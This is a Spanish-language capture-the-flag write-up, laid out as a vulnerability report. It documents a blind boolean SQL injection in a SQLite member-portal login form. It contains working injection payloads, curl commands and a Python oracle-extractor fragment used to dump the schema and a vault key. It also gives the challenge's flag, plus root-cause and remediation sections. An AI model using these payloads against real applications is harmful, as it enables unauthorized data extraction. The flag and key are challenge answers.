# Aquí no entra cualquiera: Círculo Cerrado

**Flag:** VDP{c3rr4d0_4ct4s_jun74}

**Resumen**

El formulario de `/acceso` concatena el campo `usuario` directamente en una consulta SQL sobre la base SQLite del padrón, sin parametrizar. El portal no muestra errores, pero responde con dos mensajes distintos según la consulta devuelva o no un socio: «Socio registrado en el padrón. Falta la clave.» cuando hay fila y «No encontramos ese socio en el padrón.» cuando no. Eso convierte a `usuario` en un oráculo booleano de inyección SQL ciega: con `' OR (condición) -- ` se puede extraer cualquier dato de la base sin credenciales. Se enumeró el esquema (`socios`: `id, usuario, clave, nombre, rol, activo`; `boveda`: `id, socio_id, llave, nota`) y se leyó `boveda.llave` = `LLAVE-2D7C-4A93`. Al enviarla a `POST /boveda`, la bóveda se abrió y mostró la bandera `VDP{c3rr4d0_4ct4s_jun74}`.

**Pasos para reproducir**

Base: `https://ef1fc763b15b.vpd.do`. No hace falta sesión para `/acceso`.

1. Comprobar el oráculo en `POST /acceso` (formulario con `usuario` y `clave`):

   ```
   curl -s -X POST 'https://ef1fc763b15b.vpd.do/acceso' \
     --data-urlencode "usuario=zzz' OR 1=1 -- " --data-urlencode "clave=x"
   ```

   Respuesta con «Socio registrado en el padrón. Falta la clave.». Cambiando la condición a `1=2`:

   ```
   usuario=zzz' OR 1=2 -- 
   ```

   responde «No encontramos ese socio en el padrón.». (Con un usuario inexistente como `nadie` también sale «No encontramos…»; con `invitado` sale «Socio registrado…», como dice la ayuda.) La comprobación de la clave es aparte: el propio portal indica «por el formulario no hay atajo», así que el fallo no es bypass de login sino lectura ciega de datos.

2. Identificar el motor con el mismo oráculo booleano:

   ```
   ' OR sqlite_version() IS NOT NULL --   -> «Socio registrado» (verdadero)
   ' OR version() IS NOT NULL --          -> no hay fila (falso)
   ```

   Confirma SQLite; las consultas a `sqlite_master` y `pragma_table_info` también funcionan.

3. Extraer datos con la técnica de tiempo/booleano ciega: para cada expresión se obtiene `length(CAST(COALESCE((expresión),'') AS TEXT))` y luego cada carácter con búsqueda binaria sobre `unicode(substr(..., pos, 1))`, usando `usuario = "zzz' OR (" + condición + ") -- "`. Son unas 7 peticiones por carácter (sin errores ni tiempo; solo el oráculo está/no está). Resultados obtenidos:

   - Tablas: `SELECT group_concat(name, ',') FROM sqlite_master WHERE type='table'` → `socios,sqlite_sequence,boveda`.
   - Columnas de `socios`: `SELECT group_concat(name, ',') FROM pragma_table_info('socios')` → `id,usuario,clave,nombre,rol,activo`.
   - Columnas de `boveda`: `SELECT group_concat(name, ',') FROM pragma_table_info('boveda')` → `id,socio_id,llave,nota`.
   - Filas de `boveda`: `SELECT count(*) FROM boveda` → `1`.
   - Longitud de la llave: `SELECT length(llave) FROM boveda ORDER BY id LIMIT 1` → `15` (formato fijo `LLAVE-XXXX-XXXX`).
   - Valor: `SELECT llave FROM boveda ORDER BY id LIMIT 1` → `LLAVE-2D7C-4A93` (y `socio_id` = `4`, el socio maestro).

   Fragmento del extractor usado (stdlib, contra el oráculo):

   ```python
   def oracle(cond):
       payload = "zzz' OR (" + cond + ") -- "
       data = urllib.parse.urlencode({"usuario": payload, "clave": "x"}).encode()
       # POST /acceso; True si la respuesta contiene «Socio registrado»; False si «No encontramos»
   def q(expr):  # texto de la subconsulta
       return f"CAST(COALESCE(({expr}),'') AS TEXT)"
   # length: binaria sobre length(q(expr)); cada carácter: binaria sobre unicode(substr(q(expr), pos, 1))
   # (32..126 primero; si no, rango Unicode completo)
   ```

4. Abrir la bóveda de actas con la llave extraída:

   ```
   curl -s -X POST 'https://ef1fc763b15b.vpd.do/boveda' --data-urlencode 'llave=LLAVE-2D7C-4A93'
   ```

   La página responde «La bóveda quedó abierta.» y muestra «Bandera del reto: `VDP{c3rr4d0_4ct4s_jun74}`» (llave aceptada `LLAVE-2D7C-4A93`). Sin la inyección la llave es del socio maestro y no aparece en el panel de ningún socio.

5. Controles y límites: solo se hicieron lecturas (`SELECT`/búsqueda binaria en subconsultas) sin modificar datos; no se aprovechó el oráculo para iniciar sesión (la clave se comprueba aparte), y la copia y el alcance son los del grupo. La cuenta de cortesía `invitado`/`invitado2026` sirve para ver el flujo normal del panel; la llave no está en el panel.

**Causa raíz**

El servidor construye la consulta del padrón concatenando el texto de `usuario` en el SQL (p. ej. `... WHERE usuario = '<usuario>' ...`), en vez de usar una consulta parametrizada. Una comilla simple en el campo cierra la cadena y `-- ` comenta el resto; como el portal solo distingue entre «encontrado» y «no encontrado» (no hay errores visibles), se puede inyectar una condición y observar la respuesta como bit. La tabla `boveda` guarda la `llave` del socio maestro en la misma base accesible por esa consulta, así que una consulta ciega arbitraría (la condición puede ser cualquier subconsulta) permite leer la llave y cualquier otra columna de `socios` o `boveda` sin autenticación.

**Impacto**

Cualquier persona sin cuenta puede explotar el formulario de acceso para confirmar la existencia de socios (enumeración) y extraer datos de la base —nombres, usuarios, roles, estado y la llave de la bóveda de actas— mediante peticiones repetidas. Con la llave se abre la bóveda de actas y se obtiene la bandera; en un despliegue real, la llave del socio maestro y el libro de actas son el control de acceso a la información reservada de la casa de socios, y la lectura arbitraria de la tabla `socios` expone también los datos personales y las credenciales de los socios. Se rompe la promesa de discreción («solo contesta si está o no en el padrón» sirve para filtrar, no para leer) y el aislamiento de la bóveda.

**Remediación sugerida**

1. Parametrizar la consulta del padrón: usar marcadores (`SELECT id, nombre, ... FROM socios WHERE usuario = ?` con el driver SQLite de parámetros) o un ORM, nunca concatenar `usuario`. Definir además la consulta para que solo seleccione columnas de la ficha básica (`id`, `usuario`, `nombre`, `rol`, `activo`, `clave` si se compara en la misma consulta con un hash lento), y no lea `boveda` en el login.
2. Si se mantiene la comprobación de existencia en dos pasos, limitar el formato de `usuario` (longitud y caracteres esperados) y responder de forma uniforme o con controles de tiempo/rate-limit sin revelar el resultado de la condición SQL; separar la clave con `hash` (bcrypt/scrypt/Argon2) y verificación en servidor. La llave de la bóveda debe guardarse cifrada/hashes con protección equivalente y no ser recuperable por una consulta arbitraria del login.
3. Añadir pruebas de seguridad: enviar `usuario` con `' OR 1=1 -- `, `' OR (...) -- `, comillas, `--`, `;`, etc. y comprobar que se tratan como texto literal (sin fila o sin efecto), que el número de peticiones no permite diferencia de respuesta y que no se puede leer `boveda.llave`; además prohibir múltiples sentencias y aplicar mínimo privilegio en la conexión SQLite.

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 16, «Aquí no entra cualquiera: Círculo Cerrado»; pantallas del portal `/?`, `/acceso`, `/panel` y `/boveda`; nota del bedel en la portada («el padrón siempre se consultó a mano, metiendo el nombre tal cual»).
- Evidencia: oráculo booleano en `POST /acceso` (`zzz' OR 1=1 -- ` → «Socio registrado…»; `zzz' OR 1=2 -- ` → «No encontramos…»); esquema `socios`/`boveda`; `boveda.llave = LLAVE-2D7C-4A93` (socio_id 4); `POST /boveda` → bandera `VDP{c3rr4d0_4ct4s_jun74}`.
- OWASP Top 10 2021 A03:2021 – Injection: https://owasp.org/Top10/A03_2021-Injection/ · CWE-89 SQL Injection: https://cwe.mitre.org/data/definitions/89.html
